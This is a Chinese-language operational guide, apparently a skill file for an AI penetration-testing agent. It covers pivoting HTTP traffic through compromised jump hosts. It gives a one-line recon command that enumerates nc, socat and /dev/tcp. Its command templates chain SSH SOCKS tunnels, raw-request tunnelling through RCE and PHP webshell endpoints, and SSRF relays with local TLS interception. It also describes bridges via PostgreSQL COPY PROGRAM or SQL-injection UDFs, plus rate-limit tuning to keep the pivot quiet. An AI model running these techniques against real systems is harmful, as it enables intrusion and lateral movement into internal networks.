# 跳板转发后端与常见精简容器适配指南 (`relay-backends`)

当跳板容器缺少 `curl` / `python3` / `ffuf` / `socat` 时，按 **「持久双向隧道优先 → 单请求 RCE 透传 → SSRF 包装 → 自定义桥接脚本」** 的顺序选择后端，全部统一由 `scripts/pivot_proxy.py` 在 Suisei 沙箱本地封装为 `http://127.0.0.1:<port>`。

---

## 一、跳板能力快速探针（一条命令判别）

在跳板上执行一次即可摸清可用原语，勿拆成多轮逐个探测：

```sh
id; uname -a; for c in bash sh nc ncat socat python3 python php node perl curl wget ssh; do command -v $c 2>/dev/null; done; ls -l /dev/tcp 2>/dev/null; bash -c 'echo ok >/dev/null' 2>/dev/null && echo "bash_ok"
```

---

## 二、4 类常用转发模式与命令模板

### 1. 持久 SOCKS5 隧道 + 本地封装 HTTP(S) 代理（最高吞吐，支持完整 HTTPS `CONNECT`）

适用于有 SSH 凭据、反连条件，或跳板有 `python3` / `php` / `chisel` / 静态 `socat` 时：

- **SSH 动态端口转发**：
  ```bash
  # 在 Suisei 沙箱用 background_process 长驻启动：
  ssh -N -D 127.0.0.1:1080 -o StrictHostKeyChecking=no -o ExitOnForwardFailure=yes user@JUMP_HOST
  python3 /opt/suisei-skills/pivot-http-proxy/scripts/pivot_proxy.py \
    --mode socks5 --upstream 127.0.0.1:1080 --listen 127.0.0.1:18080
  ```
- **跳板只有 Python 3（无 SSH/chisel）时**，可在跳板起一个轻量 SOCKS5/端口转发（若可从沙箱直连跳板空端口，或反向连回沙箱可控端口），再用 `--mode socks5` 封装成标准 `http_proxy` 供所有不支持 SOCKS 的工具使用。

### 2. 纯 RCE / Webshell 无工具透传（`--mode rce-http`）

跳板容器既没有 `curl`/`python3`，也不方便开持久端口时，直接在 HTTP RCE 入口上透传裸 HTTP 报文（脚本自动加 `Connection: close` 并做 Base64 编解码，免除引号/换行/二进制破坏）：

- **仅有 `bash`（`/dev/tcp` + `base64`）**：
  ```bash
  python3 /opt/suisei-skills/pivot-http-proxy/scripts/pivot_proxy.py \
    --mode rce-http \
    --rce-url 'http://JUMP_HOST/api/exec' \
    --rce-method POST \
    --rce-param cmd \
    --target-engine bash \
    --rps 3 \
    --listen 127.0.0.1:18080
  ```
- **无 `bash`（如 Alpine `ash` / Debian `dash`），改选可用的 `--target-engine`**：
  - 有 `nc` / `busybox nc`：`--target-engine nc`
  - 有 `php`（CLI 或 Webshell）：`--target-engine php`
  - 有 `python3`：`--target-engine python`
- **RCE 响应被包在 JSON 或 HTML 标签里时**，直接解包：
  - JSON 字段提取：`--extract-json-key data.output`
  - 正则捕获组提取：`--extract-regex '<pre>(.*?)</pre>'`

> 注意：若 RCE 接口本身是 Webshell `eval($_POST['x'])`（PHP 代码执行而非 `system` 命令执行），可用 `--mode cmd` 写一个 10 行 PHP socket 桥接脚本，直接在 PHP 进程里用 `stream_socket_client` 收发，甚至不用起子进程！

### 3. 仅有 SSRF / Webhook Preview 接口（`--mode ssrf`）

目标只有一个能帮发 HTTP 请求的 SSRF 接口（如 `?url=...` 或 `POST {"previewUrl": "..."}`）：

```bash
# 1) GET 参数型 SSRF
python3 /opt/suisei-skills/pivot-http-proxy/scripts/pivot_proxy.py \
  --mode ssrf \
  --ssrf-url 'http://TARGET:PORT/api/preview' \
  --ssrf-method GET \
  --url-param url \
  --rps 4 \
  --listen 127.0.0.1:18080

# 2) POST JSON 型 SSRF + JSON 响应解包 + 本地 TLS MITM（让 ffuf/curl -k 能走 HTTPS 目标）
python3 /opt/suisei-skills/pivot-http-proxy/scripts/pivot_proxy.py \
  --mode ssrf \
  --ssrf-url 'http://TARGET:PORT/api/fetch' \
  --ssrf-method POST \
  --ssrf-json '{"target":"{URL}"}' \
  --header 'Authorization: Bearer TOKEN' \
  --extract-json-key body \
  --tls-mitm \
  --rps 4 \
  --listen 127.0.0.1:18080
```

> 启用 `--tls-mitm` 后，若客户端访问 `https://internal/...`（`ffuf -x` 或 `curl -kx`），代理会在本地用 `openssl` 签发临时证书接住 `CONNECT`，再把完整 `https://...` URL 交给 SSRF 接口去请求内网 HTTPS 服务。

### 4. 非常规通道（`--mode cmd` + 自定义桥接脚本）

适用于 PostgreSQL `COPY PROGRAM`、SQLi UDF、定制 RPC 等非标准执行面：`pivot_proxy.py` 向 `--bridge-cmd` 的 stdin 传入一行 JSON：

```json
{
  "method": "GET",
  "url": "http://172.20.0.5:8080/admin",
  "host": "172.20.0.5",
  "port": 8080,
  "tls": false,
  "path": "/admin",
  "headers": {"Host": "172.20.0.5:8080"},
  "body_b64": "",
  "raw_request_b64": "..."
}
```

桥接脚本在 stdout 返回以下任意一种格式即可：
1. 原始 HTTP 响应字节（`HTTP/1.1 200 OK\r\n...\r\n\r\n<body>`）；
2. `{"raw_response_b64": "..."}`；
3. `{"status": 200, "reason": "OK", "headers": {"Content-Type": "application/json"}, "body_b64": "..."}`。

---

## 三、常见故障排查

| 现象 | 根因 | 处理方式 |
| --- | --- | --- |
| `/dev/tcp` 报 `No such file` | 跳板使用的是 `dash`/`ash` 而非 `bash` | 先切 `bash -c`，无 `bash` 时换 `--target-engine nc/php/python` |
| `base64` 返回空或截断 | 服务端未关闭连接导致 `cat <&3` 等待超时 | 确认请求已带 `Connection: close`；或改用 `nc -w` / `php` / `python` 引擎（可主动 `shutdown(SHUT_WR)`） |
| `CONNECT ... 501` | `rce-http`/`ssrf`/`cmd` 模式访问 `https://` 未开 MITM | 加 `--tls-mitm`（配合 `curl -k -x`；`ffuf` 默认忽略服务端证书） |
| 代理偶发 `502` / 跳板变慢 | 并发过高打满跳板进程或触发限速 | 把 `--rps` 降到 `2~3`，工具侧设 `ffuf -t 2`、`sqlmap --threads=2` |
